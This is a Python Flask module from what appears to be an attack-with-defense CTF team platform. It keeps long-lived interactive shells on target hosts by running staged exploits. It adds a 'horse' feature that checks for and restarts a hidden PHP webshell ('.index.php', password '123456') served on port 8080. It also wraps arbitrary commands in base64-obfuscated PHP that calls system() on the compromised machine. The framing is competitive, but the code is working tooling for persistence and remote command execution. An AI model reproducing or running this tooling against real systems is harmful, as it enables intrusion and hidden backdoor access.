"""Interactive target shells backed by the staged EXP.

A shell is a local PTY running ``python exp.py HOST PORT --shell``. The
browser polls the captured byte stream and writes keystrokes back to the PTY.
No shell command is assembled from user input; only the validated target IP,
port and a staged EXP file are used for the process arguments.
"""

import base64
import fcntl
import ipaddress
import os
import pty
import signal
import struct
import subprocess
import termios
import threading
import time
import uuid
from flask import jsonify, render_template, request

from server import app, auth, database
from server.awd import db_with_schema
from server.flag_farm import (
    _python, _resolve_exploit, _resolve_round, prepare_runtime,
)

MAX_BUFFER = 2 * 1024 * 1024
# Persistent shells are deliberately long-lived; closing the browser does not
# end them. Only an explicit close or a dead target process removes a session.
IDLE_SECONDS = 12 * 3600
_sessions = {}
_target_sessions = {}
_sessions_lock = threading.Lock()
_start_lock = threading.Lock()


def _session(session_id):
    with _sessions_lock:
        return _sessions.get(session_id)


def _drop(session_id, kill=True):
    with _sessions_lock:
        session = _sessions.pop(session_id, None)
        if session is not None:
            key = (session.get("ip"), session.get("port"))
            if _target_sessions.get(key) == session_id:
                _target_sessions.pop(key, None)
    if session is None:
        return
    process = session.get("process")
    if kill and process is not None and process.poll() is None:
        try:
            os.killpg(process.pid, signal.SIGTERM)
        except (ProcessLookupError, PermissionError):
            pass
        try:
            process.wait(timeout=3)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(process.pid, signal.SIGKILL)
            except (ProcessLookupError, PermissionError):
                pass
    try:
        os.close(session["master"])
    except OSError:
        pass


def _prune():
    cutoff = time.time() - IDLE_SECONDS
    with _sessions_lock:
        stale = [key for key, value in _sessions.items()
                 if value["last_active"] < cutoff
                 or value["eof"] or value["process"].poll() is not None]
    for key in stale:
        _drop(key)


def _find_target(ip, port):
    """Return the live persistent shell for a target, if any."""
    key = (ip, port)
    with _sessions_lock:
        session_id = _target_sessions.get(key)
        session = _sessions.get(session_id) if session_id else None
        if session is not None and not session["eof"] and session["process"].poll() is None:
            session["last_active"] = time.time()
            return session
    if session_id:
        _drop(session_id)
    return None


def _reader(session):
    master = session["master"]
    while True:
        try:
            chunk = os.read(master, 8192)
        except OSError:
            break
        if not chunk:
            break
        with session["lock"]:
            session["buffer"].extend(chunk)
            excess = len(session["buffer"]) - MAX_BUFFER
            if excess > 0:
                del session["buffer"][:excess]
                session["base"] += excess
    with session["lock"]:
        session["eof"] = True


def wait_ready(session, timeout=20):
    """Wait until the EXP has reached its interactive shell banner."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        with session["lock"]:
            text = bytes(session["buffer"]).decode(errors="replace")
        if "O.o?" in text or "CTFshow" in text:
            return True
        if session["eof"] or session["process"].poll() is not None:
            return False
        time.sleep(0.3)
    return False


def _start_shell(exploit, target, round_id=0, round_no=0):
    session_id = uuid.uuid4().hex
    runtime, script, bundle = prepare_runtime("shell-" + session_id, exploit, target)
    master, slave = pty.openpty()
    try:
        fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 40, 120, 0, 0))
        attributes = termios.tcgetattr(slave)
        attributes[3] &= ~(termios.ECHO | termios.ECHOE | termios.ECHOK | termios.ECHONL)
        termios.tcsetattr(slave, termios.TCSANOW, attributes)
        environment = os.environ.copy()
        environment.update({
            "PYTHONUNBUFFERED": "1", "TERM": "xterm-256color",
            "PWNLIB_NOTERM": "1", "NO_COLOR": "",
        })
        process = subprocess.Popen(
            [_python(), str(script), target["ip"], str(target["port"]), "--shell"],
            cwd=str(runtime), env=environment, stdin=slave, stdout=slave,
            stderr=slave, close_fds=True, start_new_session=True,
        )
    except OSError:
        os.close(master)
        os.close(slave)
        raise
    os.close(slave)
    session = {
        "id": session_id, "process": process, "master": master,
        "buffer": bytearray(), "base": 0, "eof": False,
        "lock": threading.Lock(), "exec_lock": threading.Lock(),
        "created_at": time.time(),
        "last_active": time.time(), "ip": target["ip"],
        "port": target["port"], "round_id": round_id,
        "round_no": round_no, "exploit": exploit["filename"],
    }
    with _sessions_lock:
        _sessions[session_id] = session
        _target_sessions[(target["ip"], target["port"])] = session_id
    threading.Thread(target=_reader, args=(session,), daemon=True).start()
    return session


@app.post("/api/awd/shells")
@auth.auth_required
def open_shell():
    body = request.get_json(silent=True) or request.form
    try:
        round_id = int(body.get("round_id") or 0)
        round_no = int(body.get("round_no") or 0)
    except (TypeError, ValueError):
        return jsonify(error="轮次无效"), 400
    raw_ip = str(body.get("ip") or "").strip()
    try:
        ip = str(ipaddress.ip_address(raw_ip))
        port = int(body.get("port") or 0)
    except (TypeError, ValueError):
        return jsonify(error="目标地址或端口无效"), 400
    if not 1 <= port <= 65535:
        return jsonify(error="目标地址或端口无效"), 400
    _prune()
    with _start_lock:
        session = _find_target(ip, port)
        if session is not None:
            if wait_ready(session, 5):
                return jsonify(id=session["id"], url="/shell/" + session["id"],
                               ip=ip, port=port, exploit=session["exploit"],
                               created_at=session["created_at"], reused=True)
            _drop(session["id"])
        db = db_with_schema()
        try:
            schedule, round_id, round_no = _resolve_round(
                db, {"round_id": round_id, "round_no": round_no})
            exploit = _resolve_exploit(db, round_id, round_no, body.get("exploit_id"))
        except ValueError as exc:
            return jsonify(error=str(exc)), 400
        try:
            session = _start_shell(exploit, {"ip": ip, "port": port},
                                   round_id, round_no)
        except ValueError as exc:
            return jsonify(error=str(exc)), 400
        except OSError as exc:
            app.logger.error("Failed to start shell: %s", exc)
            return jsonify(error="启动交互终端失败"), 500
        if not wait_ready(session, 20):
            _drop(session["id"])
            return jsonify(error="目标 Shell 未进入交互模式，请重试"), 504
    return jsonify(id=session["id"], url="/shell/" + session["id"],
                   ip=ip, port=port, exploit=exploit["filename"],
                   created_at=session["created_at"], reused=False)


@app.get("/api/awd/shells")
@auth.auth_required
def list_shells():
    _prune()
    with _sessions_lock:
        rows = [{
            "id": session["id"], "url": "/shell/" + session["id"],
            "ip": session["ip"], "port": session["port"],
            "round_id": session["round_id"], "round_no": session["round_no"],
            "exploit": session["exploit"], "created_at": session["created_at"],
            "last_active": session["last_active"], "eof": session["eof"],
            "alive": session["process"].poll() is None and not session["eof"],
        } for session in _sessions.values()]
    rows.sort(key=lambda item: (item["ip"], item["port"]))
    return jsonify(shells=rows)


def exec_in_shell(session, command, timeout=25):
    """Run one command in the persistent shell and return only its output.

    A unique marker wraps the command so output generated by the interactive
    terminal before/after this request is ignored. The caller must keep the
    amount of conversational output small; the horse protocol uses one command
    per HTTP request.
    """
    if session["process"].poll() is not None or session["eof"]:
        raise RuntimeError("持久会话已结束")
    with session["exec_lock"]:
        with session["lock"]:
            start = session["base"] + len(session["buffer"])
        marker = "__HORSE_{}__".format(uuid.uuid4().hex[:10])
        wrapped = "\nprintf '\\n{0}\\n'; {1}; printf '\\n{0}\\n'\n".format(marker, command)
        try:
            os.write(session["master"], wrapped.encode())
        except OSError as exc:
            raise RuntimeError("持久会话不可写") from exc
        deadline = time.time() + timeout
        text = ""
        while time.time() < deadline:
            time.sleep(0.1)
            with session["lock"]:
                base = session["base"]
                data = bytes(session["buffer"][max(start, base) - base:])
            text = data.decode(errors="replace")
            first = text.find(marker)
            if first != -1:
                second = text.find(marker, first + len(marker))
                if second != -1:
                    return text[first + len(marker):second].strip("\r\n")
        raise RuntimeError("Horse 执行超时，最后输出：{}".format(text[-300:].strip()))


def _horse_php(command):
    cmd_b64 = base64.b64encode(command.encode()).decode()
    php = r"""$c='{cmd}';
$p='a='.urlencode('system(base64_decode("'.$c.'"));');
$o=['http'=>['method'=>'POST','header'=>"Content-Type: application/x-www-form-urlencoded\r\n",'content'=>$p,'timeout'=>10]];
echo @file_get_contents('http://127.0.0.1:8080/.index.php?pass=123456',false,stream_context_create($o));"""
    php = php.replace('{cmd}', cmd_b64)
    payload_b64 = base64.b64encode(php.encode()).decode()
    return "php -r 'eval(base64_decode(\"{}\"));'".format(payload_b64)

def ensure_horse_server(session):
    """Make sure /tmp/horse/.index.php is served on 127.0.0.1:8080.

    The PHP built-in server can disappear when the target container is under
    memory pressure or after a reconnect. Horse commands call this first so a
    dead server is restarted instead of silently returning an empty response.
    """
    php = exec_in_shell(
        session, "command -v php >/dev/null 2>&1 && echo PHP_OK || echo NO_PHP",
        timeout=10)
    if "NO_PHP" in php:
        raise RuntimeError("目标未安装 PHP，请先点击“一键注入不死马”")
    files = exec_in_shell(
        session,
        "test -s /tmp/horse/.index.php && echo HORSE_FILE_OK || echo HORSE_FILE_MISSING",
        timeout=10)
    if "HORSE_FILE_MISSING" in files:
        raise RuntimeError("rcm.php 不存在，请先点击“一键注入不死马”")
    probe = (
        'php -r \'$s=@fsockopen("127.0.0.1",8080,$e,$m,1); '
        'echo $s?"HORSE_SERVER_OK":"HORSE_SERVER_DOWN"; if($s)fclose($s);\''
    )
    state = exec_in_shell(session, probe, timeout=15)
    if "HORSE_SERVER_OK" in state:
        return
    exec_in_shell(
        session,
        "cd /tmp/horse && (setsid php -S 0.0.0.0:8080 -t /tmp/horse "
        ">server.log 2>&1 < /dev/null &) ; sleep 1; echo HORSE_SERVER_STARTED",
        timeout=20)
    state = exec_in_shell(session, probe, timeout=15)
    if "HORSE_SERVER_OK" not in state:
        raise RuntimeError("Horse PHP 服务未能启动，请重新“一键注入不死马”")


@app.post("/api/awd/horses/exec")
@auth.auth_required
def horse_exec():
    body = request.get_json(silent=True) or request.form
    raw_ip = str(body.get("ip") or "").strip()
    command = body.get("command", "")
    try:
        ip = str(ipaddress.ip_address(raw_ip))
        port = int(body.get("port") or 0)
    except (TypeError, ValueError):
        return jsonify(error="目标地址或端口无效"), 400
    if not 1 <= port <= 65535:
        return jsonify(error="目标地址或端口无效"), 400
    if not isinstance(command, str) or not command.strip() or len(command) > 2000:
        return jsonify(error="命令为空或过长"), 400
    _prune()
    session = _find_target(ip, port)
    if session is None:
        return jsonify(error="该目标还没有持久会话，请先点击 EXP 终端"), 409
    try:
        ensure_horse_server(session)
        output = exec_in_shell(session, _horse_php(command.strip()))
    except RuntimeError as exc:
        return jsonify(error=str(exc)), 502
    return jsonify(output=output, ip=ip, port=port)


@app.get("/shell/<session_id>")
@auth.auth_required
def shell_page(session_id):
    session = _session(session_id)
    if session is None:
        return "终端会话不存在或已结束", 404
    return render_template("shell.html", session_id=session_id,
                           target="{}:{}".format(session["ip"], session["port"]))


@app.get("/api/awd/shells/<session_id>/output")
@auth.auth_required
def shell_output(session_id):
    session = _session(session_id)
    if session is None:
        return jsonify(error="终端会话不存在", eof=True), 404
    raw = request.args.get("offset", "0")
    if len(raw) > 12 or not raw.isascii() or not raw.isdecimal():
        return jsonify(error="偏移无效"), 400
    offset = int(raw)
    with session["lock"]:
        base = session["base"]
        start = max(offset, base)
        data = bytes(session["buffer"][start - base:])
        next_offset = base + len(session["buffer"])
        eof = session["eof"] or session["process"].poll() is not None
    session["last_active"] = time.time()
    return jsonify(offset=start, next=next_offset, eof=eof,
                   data=base64.b64encode(data).decode())


@app.post("/api/awd/shells/<session_id>/input")
@auth.auth_required
def shell_input(session_id):
    session = _session(session_id)
    if session is None:
        return jsonify(error="终端会话不存在"), 404
    body = request.get_json(silent=True) or request.form
    data = body.get("data", "")
    if not isinstance(data, str) or len(data) > 4096:
        return jsonify(error="输入无效"), 400
    try:
        os.write(session["master"], data.encode())
    except OSError:
        return jsonify(error="终端已结束"), 409
    session["last_active"] = time.time()
    return jsonify(ok=True)


@app.delete("/api/awd/shells/<session_id>")
@auth.auth_required
def close_shell(session_id):
    _drop(session_id)
    return jsonify(ok=True)
